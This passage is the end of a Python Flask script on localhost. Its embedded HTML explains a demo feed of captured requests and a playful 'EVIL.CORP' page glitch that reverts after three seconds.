  <h2>What will actually appear on screen</h2>
  <p>
    Each captured request shows as a card in the feed -- <code class="inline">METHOD</code>,
    <code class="inline">path</code>, timestamp, and any query params or body.
    The page briefly glitches, Carl is replaced by your evil image, the copy flips to
    EVIL.CORP voice, the counter bumps, then it smoothly reverts after 3 seconds.
  </p>

  <a class="back-link" href="/">← back to the portal</a>
</div>
</body>
</html>
"""


if __name__ == "__main__":
    banner()
    app.run(host="127.0.0.1", port=9999, debug=False, threaded=True, use_reloader=False)